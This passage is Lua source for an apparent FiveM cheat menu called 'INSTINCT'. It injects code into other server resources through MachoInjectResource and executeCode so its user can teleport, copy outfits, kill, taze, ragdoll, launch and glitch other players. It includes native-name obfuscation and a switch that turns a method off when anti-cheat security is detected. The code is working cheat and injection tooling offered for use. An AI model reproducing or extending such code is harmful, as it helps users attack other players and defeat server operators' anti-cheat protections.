                                local max = GetNumberOfPedDrawableVariations(ped, 7)
                                if max == 0 then
                                    max = GetNumberOfPedDrawableVariations(ped, 11)
                                end

                                local t = {}
                                for i = 0, max do t[#t+1] = tostring(i) end
                                return t
                            end)(),
                            onSelect = function(v)
                                MachoInjectResourceRaw('illenium-appearance', string.format([[
                                    local ped = PlayerPedId()

                                    if GetNumberOfPedDrawableVariations(ped, 7) > 0 then
                                        SetPedComponentVariation(ped, 7, tonumber(%s), 0, 0)
                                    else
                                        SetPedComponentVariation(ped, 11, tonumber(%s), 0, 0)
                                    end
                                ]], v))
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Pants",
                            scrollType = "onEnter",
                            value = 1,
                            values = (function()
                                local ped = PlayerPedId()
                                local max = GetNumberOfPedDrawableVariations(ped, 4)
                                local t = {}
                                for i = 0, max do t[#t+1] = tostring(i) end
                                return t
                            end)(),
                            onSelect = function(v)
                                MachoInjectResourceRaw('illenium-appearance', string.format([[
                                    SetPedComponentVariation(PlayerPedId(), 4, tonumber(%s), 0, 0)
                                ]], v))
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Shoes",
                            scrollType = "onEnter",
                            value = 1,
                            values = (function()
                                local ped = PlayerPedId()
                                local max = GetNumberOfPedDrawableVariations(ped, 6)
                                local t = {}
                                for i = 0, max do t[#t+1] = tostring(i) end
                                return t
                            end)(),
                            onSelect = function(v)
                                MachoInjectResourceRaw('illenium-appearance', string.format([[
                                    SetPedComponentVariation(PlayerPedId(), 6, tonumber(%s), 0, 0)
                                ]], v))
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Hands / Arms",
                            scrollType = "onEnter",
                            value = 1,
                            values = (function()
                                local ped = PlayerPedId()
                                local max = GetNumberOfPedDrawableVariations(ped, 3)
                                local t = {}
                                for i = 0, max do t[#t+1] = tostring(i) end
                                return t
                            end)(),
                            onSelect = function(v)
                                MachoInjectResourceRaw('illenium-appearance', string.format([[
                                    SetPedComponentVariation(PlayerPedId(), 3, tonumber(%s), 0, 0)
                                ]], v))
                            end
                        },
                        {
                            type = "scrollable",
                            label = "Glasses",
                            scrollType = "onEnter",
                            value = 1,
                            values = (function()
                                local ped = PlayerPedId()
                                local max = GetNumberOfPedPropDrawableVariations(ped, 1)
                                local t = {}
                                for i = 0, max do t[#t+1] = tostring(i) end
                                return t
                            end)(),
                            onSelect = function(v)
                                MachoInjectResourceRaw('illenium-appearance', string.format([[
                                    local ped = PlayerPedId()
                                    ClearPedProp(ped, 1)
                                    SetPedPropIndex(ped, 1, tonumber(%s), 0, true)
                                ]], v))
                            end
                        },
                        { type = "divider", label = "Illenium Appearance" },
                        { icon = "", type = "scrollable", value = 1, values = { "Clothing Menu", "Save Outfit", "Reload Skin", "Barber Shop", "Tattoo Shop"}, label = "Appearance",
                            onSelect = function(value)
                                if value == "Clothing Menu" then
                                    if GetResourceState("ars_ambulancejob") == "started" then
                                        MachoInjectResource2(NewThreadNs, 'ars_ambulancejob', [[
                                            openWardrobe()
                                        ]])
                                    elseif GetResourceState("cfx-praryo-groups") == "started" then
                                        executeCode('cfx-praryo-groups', [[
                                            SafeRunNative(TriggerEvent, 'illenium-appearance:client:openOutfitMenuPraryo') 
                                        ]])
                                    else
                                        executeCode('any', [[
                                            SafeRunNative(TriggerEvent, 'illenium-appearance:client:openClothingShop', true) 
                                        ]])
                                    end
                                elseif value == "Save Outfit" then
                                    executeCode('any', [[
                                        SafeRunNative(TriggerEvent, 'illenium-appearance:client:saveOutfit')
                                    ]])
                                elseif value == "Reload Skin" then
                                    executeCode('any', [[
                                        SafeRunNative(TriggerEvent, 'illenium-appearance:client:reloadSkin')
                                    ]])
                                elseif value == "Barber Shop" then
                                    executeCode('any', [[
                                        SafeRunNative(TriggerEvent, 'illenium-appearance:client:OpenBarberShop', true)
                                    ]])
                                elseif value == "Tattoo Shop" then
                                    executeCode('any', [[
                                        SafeRunNative(TriggerEvent, 'illenium-appearance:client:OpenTattooShop', true)
                                    ]])
                                end
                            end
                        },
                    },
                },
            }
        },
        {
            icon = "ph ph-user",
            label = "Online Options",
            type = "subMenu",
            categories = {
                {
                    label = "List",
                    tabs = {
                        { type = "button", label = "Select Everyone" },
                        { type = "button", label = "Un-Select Everyone" },
                        { type = "button", label = "Clear Selection" },
                        { type = "divider", label = "Nearby Players" },
                    }
                },
                {
                    label = "Safe",
                    tabs = {
                        { icon = "", type = "scrollable", value = 1, values = {"Player", "Vehicle"}, label = "Teleport", desc = 'This will teleport you to the selected player',
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end
                                if value == "Player" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        local player = GetPlayerFromServerId(playerId)
                                        if player == -1 or not DoesEntityExist(GetPlayerPed(player)) then
                                            self:Notify("error", "INSTINCT", "There was an error while trying to teleport to that player! (ERR:1)", 3000)
                                            CPlayers[playerId] = nil
                                            INSTINCT:UpdateListMenu()
                                            return
                                        end

                                        executeCode('any', string.format([[
                                            local targetID = %d
                                            local targetPed = GetPlayerPed(GetPlayerFromServerId(targetID))
                                            local mePed = PlayerPedId()

                                            if DoesEntityExist(targetPed) then
                                                local coords = GetEntityCoords(targetPed)
                                                SafeRunNative(SetPedCoordsKeepVehicle, mePed, coords.x, coords.y, coords.z + 1.0)
                                            end
                                        ]], player))
                                        self:Notify("success", "INSTINCT", ("You have teleported to %s - [%s]!"):format(GetPlayerName(GetPlayerFromServerId(playerId)), playerId), 3000)
                                    end
                                elseif value == "Vehicle" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        local player = GetPlayerFromServerId(playerId)
                                        if player == -1 or not DoesEntityExist(GetPlayerPed(player)) then
                                            self:Notify("error", "INSTINCT", "There was an error while trying to teleport to that player! (ERR:1)", 3000)
                                            CPlayers[playerId] = nil
                                            INSTINCT:UpdateListMenu()
                                            return
                                        end

                                        local veh = GetVehiclePedIsIn(GetPlayerPed(player), 0)

                                        if IsVehicleSeatFree(veh, 0) then
                                            SetPedIntoVehicle(PlayerPedId(), veh, 0)
                                        else
                                            if IsVehicleSeatFree(veh, 1) then
                                                SetPedIntoVehicle(PlayerPedId(), veh, 1)
                                            else
                                                if IsVehicleSeatFree(veh, 2) then
                                                    SetPedIntoVehicle(PlayerPedId(), veh, 2)
                                                else
                                                    if IsVehicleSeatFree(veh, 3) then
                                                        SetPedIntoVehicle(PlayerPedId(), veh, 3)
                                                    else
                                                        self:Notify("error", "INSTINCT", "No free seats in vehicle", 3000)
                                                    end
                                                end
                                            end
                                        end
                                    end
                                end
                            end
                        },
                        { type = "button", label = "Steal Outfit",
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end
                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local targetServerId = targetPlayers[1]
                                local function _b(str)
                                    local t = {}
                                    for i = 1, #str do t[i] = string.byte(str, i) end
                                    return t
                                end
                                local function _d(tbl)
                                    local s = ""
                                    for i = 1, #tbl do s = s .. string.char(tbl[i]) end
                                    return s
                                end
                                local function _g(n)
                                    local k = _d(n)
                                    local f = _G[k]
                                    return f
                                end

                                local function findClientIdByServerId(sid)
                                    local players = _g(_b("GetActivePlayers"))()
                                    for _, pid in ipairs(players) do
                                        if _g(_b("GetPlayerServerId"))(pid) == sid then
                                            return pid
                                        end
                                    end
                                    return -1
                                end

                                local function CopyClothing(targetSid)
                                    local clientId = findClientIdByServerId(targetSid)
                                    if clientId == -1 then
                                        return
                                    end

                                    local targetPed = _g(_b("GetPlayerPed"))(clientId)
                                    local myPed = _g(_b("PlayerPedId"))()

                                    if _g(_b("DoesEntityExist"))(targetPed) and _g(_b("DoesEntityExist"))(myPed) then
                                        _g(_b("SetPedComponentVariation"))(myPed, 1,  _g(_b("GetPedDrawableVariation"))(targetPed, 1),  _g(_b("GetPedTextureVariation"))(targetPed, 1),  0)
                                        _g(_b("SetPedComponentVariation"))(myPed, 3,  _g(_b("GetPedDrawableVariation"))(targetPed, 3),  _g(_b("GetPedTextureVariation"))(targetPed, 3),  0)
                                        _g(_b("SetPedComponentVariation"))(myPed, 4,  _g(_b("GetPedDrawableVariation"))(targetPed, 4),  _g(_b("GetPedTextureVariation"))(targetPed, 4),  0)
                                        _g(_b("SetPedComponentVariation"))(myPed, 6,  _g(_b("GetPedDrawableVariation"))(targetPed, 6),  _g(_b("GetPedTextureVariation"))(targetPed, 6),  0)
                                        _g(_b("SetPedComponentVariation"))(myPed, 8,  _g(_b("GetPedDrawableVariation"))(targetPed, 8),  _g(_b("GetPedTextureVariation"))(targetPed, 8),  0)
                                        _g(_b("SetPedComponentVariation"))(myPed, 9,  _g(_b("GetPedDrawableVariation"))(targetPed, 9),  _g(_b("GetPedTextureVariation"))(targetPed, 9),  0)
                                        _g(_b("SetPedComponentVariation"))(myPed, 10, _g(_b("GetPedDrawableVariation"))(targetPed, 10), _g(_b("GetPedTextureVariation"))(targetPed, 10), 0)
                                        _g(_b("SetPedComponentVariation"))(myPed, 11, _g(_b("GetPedDrawableVariation"))(targetPed, 11), _g(_b("GetPedTextureVariation"))(targetPed, 11), 0)

                                        _g(_b("SetPedPropIndex"))(myPed, 0, _g(_b("GetPedPropIndex"))(targetPed, 0), _g(_b("GetPedPropTextureIndex"))(targetPed, 0), true)
                                        _g(_b("SetPedPropIndex"))(myPed, 1, _g(_b("GetPedPropIndex"))(targetPed, 1), _g(_b("GetPedPropTextureIndex"))(targetPed, 1), true)
                                        _g(_b("SetPedPropIndex"))(myPed, 2, _g(_b("GetPedPropIndex"))(targetPed, 2), _g(_b("GetPedPropTextureIndex"))(targetPed, 2), true)
                                    end
                                end

                                CopyClothing(targetServerId)
                                self:Notify("success", "INSTINCT", "Copied clothing!", 5000)
                            end
                        },
                        { type = "button", label = "Glitch Player", desc = 'This will attempt to launch the player into the sky',
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local mySid = GetPlayerServerId(PlayerId())

                                CreateThread(function()
                                    for i = 1, #targetPlayers do
                                        local sid = tonumber(targetPlayers[i])
                                        if sid and sid ~= mySid then
                                            MachoInjectResource(targetSafeRes, string.format([[
                                                local kinginaRunning = false
                                                local NEARBY_RADIUS = 300.0

                                                local function doKingina(targetPed, originalCoords)
                                                    local myPed = PlayerPedId()
                                                    if not DoesEntityExist(myPed) then return end
                                                    if not DoesEntityExist(targetPed) or IsEntityDead(targetPed) then return end

                                                    local targetCoords = GetEntityCoords(targetPed)
                                                    local teleported = false

                                                    if #(originalCoords - targetCoords) > 8.0 then
                                                        local angle = math.random() * 2 * math.pi
                                                        local radiusOffset = math.random(5, 9)

                                                        SetEntityCoordsNoOffset(
                                                            myPed,
                                                            targetCoords.x + math.cos(angle) * radiusOffset,
                                                            targetCoords.y + math.sin(angle) * radiusOffset,
                                                            targetCoords.z,
                                                            false, false, false
                                                        )

                                                        SetEntityVisible(myPed, false, false)
                                                        teleported = true
                                                        Wait(120)
                                                    end

                                                    ClearPedTasksImmediately(myPed)

                                                    SetEntityCoordsNoOffset(
                                                        myPed,
                                                        targetCoords.x,
                                                        targetCoords.y,
                                                        targetCoords.z + 0.5,
                                                        false, false, false
                                                    )

                                                    Wait(50)

                                                    AttachEntityToEntityPhysically(
                                                        myPed,
                                                        targetPed,
                                                        0,
                                                        0.0, 0.0, 0.0,
                                                        150.0, 0.0, 0.0,
                                                        0.0, 0.0, 0.0,
                                                        1, false, false, 1, 2
                                                    )

                                                    Wait(160)
                                                    DetachEntity(myPed, true, true)

                                                    ClearPedTasksImmediately(myPed)
                                                    ClearPedSecondaryTask(myPed)
                                                    SetEntityCollision(myPed, true, true)
                                                    SetEntityAlpha(myPed, 255, false)
                                                    SetEntityVisible(myPed, true, false)
                                                    SetPedCanRagdoll(myPed, false)
                                                    FreezeEntityPosition(myPed, false)

                                                    Wait(10)

                                                    SetEntityCoordsNoOffset(
                                                        myPed,
                                                        originalCoords.x,
                                                        originalCoords.y,
                                                        originalCoords.z,
                                                        false, false, false
                                                    )

                                                    if teleported then
                                                        SetEntityVisible(myPed, true, false)
                                                    end
                                                end

                                                CreateThread(function()
                                                    if kinginaRunning then return end
                                                    kinginaRunning = true

                                                    local myPed = PlayerPedId()
                                                    if not DoesEntityExist(myPed) then kinginaRunning = false return end

                                                    local originalCoords = GetEntityCoords(myPed)

                                                    local sid = %d
                                                    local player = GetPlayerFromServerId(sid)
                                                    if not player or player == -1 then kinginaRunning = false return end

                                                    local targetPed = GetPlayerPed(player)
                                                    if not DoesEntityExist(targetPed) or IsEntityDead(targetPed) then kinginaRunning = false return end

                                                    doKingina(targetPed, originalCoords)

                                                    kinginaRunning = false
                                                end)
                                            ]], sid))
                                        end
                                    end
                                end)
                                self:Notify("success", "INSTINCT", "Attempting to Glitch Player", 5000)
                            end
                        },
                        { type = "button", label = "Send To Sky", desc = 'This will Send To Sky the target.',
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local targetID = tonumber(targetPlayers[1])

                                MachoInjectResource("any", string.format([[
                                    local targetServerId = %s
                                    local playerPed = PlayerPedId()
                                    local originalCoords = GetEntityCoords(playerPed)
                                    
                                    Wait(250)
                                    
                                    GiveWeaponToPed(playerPed, GetHashKey("gadget_parachute"), 1, false, true)
                                    
                                    for _, playerIdx in ipairs(GetActivePlayers()) do
                                        if GetPlayerServerId(playerIdx) == targetServerId then
                                            local targetPed = GetPlayerPed(playerIdx)
                                            local targetCoords = GetEntityCoords(targetPed)
                                            
                                            local underTargetZ = targetCoords.z - 50.0
                                            SetEntityCoords(playerPed, targetCoords.x, targetCoords.y, underTargetZ, false, false, false, true)
                                            SetEntityVisible(playerPed, false, false)
                                            SetEntityAlpha(playerPed, 0, false)
                                            Wait(500)
                                            TaskParachute(playerPed, false)
                                            
                                            local ticks = 0
                                            while not IsPedInParachuteFreeFall(playerPed) and ticks < 30 do
                                                Wait(100)
                                                ticks = ticks + 1
                                            end
                                            if IsPedInParachuteFreeFall(playerPed) then
                                                ApplyForceToEntity(playerPed, 1, 0.0, 0.0, 90000.0, 0.0, 0.0, 0.0, 0, true, true, true, false, true)
                                            end
                                            
                                            Wait(1000)
                                            SetEntityVisible(playerPed, true, false)
                                            SetEntityCollision(playerPed, true, true)
                                            ResetEntityAlpha(playerPed)
                                            SetEntityCoords(playerPed, originalCoords.x, originalCoords.y, originalCoords.z, false, false, false, true)
                                            break
                                        end
                                    end
                                ]], targetID))
                                self:Notify("success", "INSTINCT", "Attempting to Send to Sky the Player", 5000)
                            end
                        },
                        { icon = "", type = "scrollable", value = 1, values = {"Method 1", "Method 2"}, label = "Kill Player", desc = 'Kills selected player',
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                if value == "Method 1" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoInjectResource(targetSafeRes, string.format([[
                                            CreateThread(function()
                                                local weaponName = 'vehicle_weapon_subcar_mg'
                                                local ammoAmount = 999
                                                local targetSid = %d
                                                local weapon = GetHashKey(weaponName)

                                                RequestWeaponAsset(weapon, 31, 26)
                                                while not HasWeaponAssetLoaded(weapon) do
                                                    Wait(0)
                                                end

                                                local selfPed = PlayerPedId()
                                                GiveDelayedWeaponToPed(selfPed, weapon, ammoAmount, true)
                                                SetPedAmmo(selfPed, weapon, ammoAmount)

                                                local targetPed = GetPlayerPed(GetPlayerFromServerId(targetSid))

                                                if DoesEntityExist(targetPed) and not IsPedDeadOrDying(targetPed, true) then
                                                    local targetCoords = GetEntityCoords(targetPed)
                                                    local fromCoords = targetCoords + vec3(0.0, 0.0, 0.1)

                                                    ShootSingleBulletBetweenCoords(fromCoords.x, fromCoords.y, fromCoords.z, targetCoords.x, targetCoords.y, targetCoords.z, 999999, true, weapon, selfPed, true, false, 999999.0)

                                                    SetPedUsingActionMode(selfPed, true, -1, 1)
                                                    SetPedCurrentWeaponVisible(selfPed, false, false, true, true)
                                                end

                                                SetPedUsingActionMode(selfPed, false, -1, 'DEFAULT_ACTION')
                                                RemoveWeaponFromPed(selfPed, weapon)
                                                SetCurrentPedWeapon(selfPed, 'weapon_unarmed', true)
                                            end)
                                        ]], playerId))
                                    end
                                elseif value == "Method 2" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoInjectResource(targetSafeRes, string.format([[
                                            local weaponName = 'weapon_appistol'
                                            local ammoAmount = 999
                                            local targetSid = %d

                                            CreateThread(function()
                                                local weapon = GetHashKey(weaponName)

                                                RequestWeaponAsset(weapon, 31, 26)
                                                while not HasWeaponAssetLoaded(weapon) do
                                                    Wait(0)
                                                end

                                                local selfPed = PlayerPedId()
                                                GiveDelayedWeaponToPed(selfPed, weapon, ammoAmount, true)
                                                SetPedAmmo(selfPed, weapon, ammoAmount)

                                                local targetPed = GetPlayerPed(GetPlayerFromServerId(targetSid))

                                                if DoesEntityExist(targetPed) and not IsPedDeadOrDying(targetPed, true) then
                                                    local targetCoords = GetEntityCoords(targetPed)
                                                    local fromCoords = targetCoords + vec3(0.0, 0.0, 0.1)

                                                    ShootSingleBulletBetweenCoords(fromCoords.x, fromCoords.y, fromCoords.z, targetCoords.x, targetCoords.y, targetCoords.z, 999999, true, weapon, selfPed, true, false, 999999.0)

                                                    SetPedUsingActionMode(selfPed, true, -1, 1)
                                                    SetPedCurrentWeaponVisible(selfPed, false, false, true, true)
                                                end

                                                SetPedUsingActionMode(selfPed, false, -1, 'DEFAULT_ACTION')
                                                RemoveWeaponFromPed(selfPed, weapon)
                                                SetCurrentPedWeapon(selfPed, 'weapon_unarmed', true)
                                            end)
                                        ]], playerId))
                                    end
                                end
                            end
                        },
                        { type = "button", label = "Taze Player", desc = 'Tazes selected player.',
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local targetID = tonumber(targetPlayers[1])

                                MachoInjectResource("any", string.format([[
                                    local weaponName = 'weapon_stungun'
                                    local ammoAmount = 999
                                    local targetSid = %d

                                    CreateThread(function()
                                        local weapon = GetHashKey(weaponName)

                                        RequestWeaponAsset(weapon, 31, 26)
                                        while not HasWeaponAssetLoaded(weapon) do
                                            Wait(0)
                                        end

                                        local selfPed = PlayerPedId()
                                        GiveDelayedWeaponToPed(selfPed, weapon, ammoAmount, true)
                                        SetPedAmmo(selfPed, weapon, ammoAmount)

                                        local targetPed = GetPlayerPed(GetPlayerFromServerId(targetSid))

                                        if DoesEntityExist(targetPed) and not IsPedDeadOrDying(targetPed, true) then
                                            local targetCoords = GetEntityCoords(targetPed)
                                            local fromCoords = targetCoords + vec3(0.0, 0.0, 0.1)

                                            ShootSingleBulletBetweenCoords(fromCoords.x, fromCoords.y, fromCoords.z, targetCoords.x, targetCoords.y, targetCoords.z, 0, true, weapon, selfPed, true, false, 999999.0)

                                            SetPedUsingActionMode(selfPed, true, -1, 1)
                                            SetPedCurrentWeaponVisible(selfPed, false, false, true, true)
                                        end

                                        SetPedUsingActionMode(selfPed, false, -1, 'DEFAULT_ACTION')
                                        RemoveWeaponFromPed(selfPed, weapon)
                                        SetCurrentPedWeapon(selfPed, 'weapon_unarmed', true)
                                    end)
                                ]], targetID))
                            end
                        },
                        {
                            type = "button",
                            label = "Ragdoll Player",
                            desc = 'Force the selected player to fall over dont spam or you gonna killed the target.',
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local targetID = tonumber(targetPlayers[1])
                                MachoInjectResource("any", string.format([[
                                    local targetSid = %d
                                    local weapon = 'weapon_snowball'

                                    CreateThread(function()
                                        RequestWeaponAsset(weapon, 31, 26)
                                        while not HasWeaponAssetLoaded(weapon) do Wait(0) end

                                        local selfPed = PlayerPedId()
                                        local targetPed = GetPlayerPed(GetPlayerFromServerId(targetSid))

                                        if DoesEntityExist(targetPed) and not IsPedDeadOrDying(targetPed, true) then
                                            local boneTarget = GetPedBoneCoords(targetPed, 31086, 0.0, 0.0, 0.0)
                                            local fromCoords = boneTarget + vec3(0.0, 0.0, 0.1)

                                            ShootSingleBulletBetweenCoords(fromCoords.x, fromCoords.y, fromCoords.z, boneTarget.x, boneTarget.y, boneTarget.z, 0, true, weapon, selfPed, false, true, 0.0)
                                            SetPedUsingActionMode(selfPed, true, -1, 1)
                                            SetPedCurrentWeaponVisible(selfPed, false, false, true, true)
                                            local forward = GetEntityForwardVector(targetPed)
                                            SetPedCanRagdoll(targetPed, true)
                                            SetPedToRagdoll(targetPed, 3000, 3000, 0, true, true, false)
                                            ApplyForceToEntity(targetPed, 1, -forward.x * 5.0, -forward.y * 5.0, 0.0, 0.0, 0.0, 0.0, 0, false, true, true, false, true)
                                        end
                                        SetPedUsingActionMode(selfPed, false, -1, 'DEFAULT_ACTION')
                                        RemoveWeaponFromPed(selfPed, weapon)
                                        SetCurrentPedWeapon(selfPed, 'weapon_unarmed', true)
                                    end)
                                ]], targetID))
                                self:Notify("success", "INSTINCT", "Ragdolled ID: " .. targetID, 3000)
                            end
                        },
                        {
                            type = "button",
                            label = "Make Player Invisible",
                            onSelect = function()
                                local targetPlayers = {}
                                for serverId, isSelected in pairs(CPlayers) do
                                    if isSelected then targetPlayers[#targetPlayers + 1] = serverId end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                local targetID = tonumber(targetPlayers[1])

                                MachoInjectResource(targetSafeRes, string.format([[
                                    local sid = %d
                                    local myPed = PlayerPedId()
                                    local targetPlayer = GetPlayerFromServerId(sid)
                                    local playerPed = GetPlayerPed(targetPlayer)
                                    
                                    if DoesEntityExist(playerPed) then
                                        local oldCoords = GetEntityCoords(myPed)
                                        local oldHeading = GetEntityHeading(myPed)
                                        local playerCoords = GetEntityCoords(playerPed)
                                        local playerHeading = GetEntityHeading(playerPed)

                                        SetEntityCoords(myPed, playerCoords.x, playerCoords.y, playerCoords.z, false, false, false, false)
                                        SetEntityHeading(myPed, playerHeading)
                                        Wait(200)
                                        SetEntityVisible(myPed, false, false)
                                        SetEntityAlpha(myPed, 0, false)
                                        ExecuteCommand("carry")
                                        Wait(500)
                                        ExecuteCommand("carry")
                                        Wait(200)
                                        SetEntityCoords(myPed, oldCoords.x, oldCoords.y, oldCoords.z, false, false, false, false)
                                        SetEntityHeading(myPed, oldHeading)
                                        SetEntityVisible(myPed, true, false)
                                        SetEntityCollision(myPed, true, true)
                                        ResetEntityAlpha(myPed)
                                    end
                                ]], targetID))

                                self:Notify("success", "INSTINCT", "Successfully make player invisible", 3000)
                            end
                        },
                        { icon = "", type = "scrollable", value = 1, values = { "Method 1", "Method 2", "Method 3"}, label = "Launch Player", desc = 'This will attempt to launch the player into the sky',
                            onSelect = function(value)
                                local targetPlayers = {}
                                for serverId, checked in pairs(CPlayers) do
                                    if checked then
                                        targetPlayers[#targetPlayers + 1] = serverId
                                    end
                                end

                                if #targetPlayers == 0 then
                                    self:Notify("error", "INSTINCT", "You must select a player to do this!", 3000)
                                    return
                                end

                                if value == "Method 1" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoInjectResource(targetRes, [[
                                            CreateThread(function()
                                                local targetId = tonumber(]] .. playerId .. [[)
                                                local targetPlayer = GetPlayerFromServerId(targetId)
                                                if targetPlayer == -1 then return end
                                                local ped = GetPlayerPed(targetPlayer)
                                                if not DoesEntityExist(ped) then return end

                                                local model = joaat("bmx")
                                                RequestModel(model)
                                                while not HasModelLoaded(model) do Wait(0) end
                                                local coords = GetEntityCoords(ped)
                                                local obj = CreateObject(model, coords.x, coords.y, coords.z - 5.0, true, true, false)
                                                if not DoesEntityExist(obj) then return end
                                                SetEntityVisible(obj, false, false)
                                                SetEntityInvincible(obj, true)
                                                FreezeEntityPosition(obj, false)
                                                
                                                AttachEntityToEntityPhysically(
                                                    obj,
                                                    ped,
                                                    -1e38,
                                                    1e26,
                                                    0,
                                                    1e38,
                                                    -1e38,
                                                    800990.0,
                                                    19980.0,
                                                    1e26,
                                                    99999.0,
                                                    true,
                                                    true,
                                                    false,
                                                    false,
                                                    0
                                                )
                                                for i = 1, 20 do
                                                    if DoesEntityExist(obj) then
                                                        SetEntityVelocity(obj, 0.0, 0.0, 500.0 + (i * 50.0))
                                                        Wait(10)
                                                    end
                                                end
                                                
                                                Wait(100)
                                                DeleteEntity(obj)
                                                SetModelAsNoLongerNeeded(model)
                                            end)
                                        ]])
                                    end
                                    self:Notify("success", "INSTINCT", "Launching Target...", 3000)
                                elseif value == "Method 2" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        MachoInjectResource(targetRes, [[
                                            CreateThread(function()
                                                local targetId = tonumber(]] .. playerId .. [[)
                                                local targetPlayer = GetPlayerFromServerId(targetId)
                                                if targetPlayer == -1 then return end
                                                local me = GetPlayerPed(targetPlayer)
                                                if not DoesEntityExist(me) then return end

                                                local models = {joaat("adder"), joaat("bmx"), joaat("adder")}
                                                for _, m in ipairs(models) do
                                                    RequestModel(m)
                                                    while not HasModelLoaded(m) do Wait(0) end
                                                end

                                                local function spawnAndYeet(modelName, forceZ, offsetMult)
                                                    local coords = GetEntityCoords(ped)
                                                    local obj = CreateObject(modelName, coords.x, coords.y, coords.z - 10.0, true, true, false)
                                                    if not DoesEntityExist(obj) then return end
                                                    SetEntityVisible(obj, false, false)
                                                    SetEntityInvincible(obj, true)
                                                    FreezeEntityPosition(obj, false)
                                                    
                                                    AttachEntityToEntityPhysically(
                                                        obj, me, 0, 0, 0.0, 0.0, 0.0, 0.0, 0.0, 0.0,
                                                        9999999.0, 9999999.0, 9999999.0, 25.0, 106.0, 900.0,
                                                        true, true, true, false, 0
                                                    )

                                                    for i = 1, 1500 do
                                                        if DoesEntityExist(obj) and DoesEntityExist(me) then
                                                            SetEntityCollision(me, false, false)
                                                            SetEntityVelocity(obj, 0.0, 0.0, 99999.0)
                                                            SetEntityVelocity(me, 0.0, 0.0, 99999.0)
                                                            
                                                            local cur = GetEntityCoords(me)
                                                            SetEntityCoordsNoOffset(me, cur.x, cur.y, cur.z + (500.0 * offsetMult), false, false, false)
                                                            Wait(0)
                                                        end
                                                    end
                                                    DeleteEntity(obj)
                                                end

                                                spawnAndYeet(models[1], 50000000.0, 100)
                                                Wait(10)
                                                spawnAndYeet(models[2], 80000000.0, 150)
                                                Wait(10)
                                                spawnAndYeet(models[3], 999990999.0, 200)

                                                SetEntityCollision(me, true, true)
                                                for _, m in ipairs(models) do SetModelAsNoLongerNeeded(m) end
                                            end)
                                        ]])
                                    end
                                    self:Notify("success", "INSTINCT", "Launch V2 Engaged", 3000)
                                elseif value == "Method 3" then
                                    for _, playerId in ipairs(targetPlayers) do
                                        if IsDetections then
                                            self:Notify("info", "INSTINCT", "Security detected Method disabled.", 3000)
                                        else
                                            executeCode(targetSafeRes, string.format([[
                                                local targetSid = %d
                                                local function GetPlayerFromServerId(serverId)
                                                    for _, player in ipairs(GetActivePlayers()) do
                                                        if GetPlayerServerId(player) == serverId then
                                                            return player
                                                        end
                                                    end
                                                    return nil
                                                end

                                                SafeRunNative(CreateThread, function()
                                                    local clientId = GetPlayerFromServerId(targetSid)
                                                    if not clientId then return end

                                                    local selected_ped = GetPlayerPed(clientId)
                                                    if not selected_ped or not IsEntityAPed(selected_ped) or selected_ped == PlayerPedId() then
                                                        return
                                                    end

                                                    local d = GetEntityCoords(PlayerPedId())
                                                    local selected_coords = GetEntityCoords(selected_ped)
                                                    local nearestVehicle = GetClosestVehicle(selected_coords.x, selected_coords.y, selected_coords.z, 100.0, 0, 71)

                                                    if not DoesEntityExist(nearestVehicle) then return end
                                                    SafeRunNative(Wait, 1000)
                                                    SafeRunNative(SetPedIntoVehicle, PlayerPedId(), nearestVehicle, -1)

                                                    local timer = GetGameTimer() + 1300
                                                    while (not SafeRunNative(NetworkHasControlOfEntity, nearestVehicle)) and GetGameTimer() < timer do
                                                        SafeRunNative(NetworkRequestControlOfEntity, nearestVehicle)
                                                        SafeRunNative(Wait, 1)
                                                    end

                                                    SafeRunNative(AttachEntityToEntityPhysically, 
                                                        nearestVehicle,
                                                        selected_ped,
                                                        -1e38,
                                                        1e26,
                                                        0,
                                                        1e38,
                                                        -1e38,
                                                        800990.0,
                                                        19980.0,
                                                        1e26,
                                                        99999.0,
                                                        true,
                                                        true,
                                                        false,
                                                        false,
                                                        0
                                                    )

                                                    SafeRunNative(ClearPedTasks, PlayerPedId())
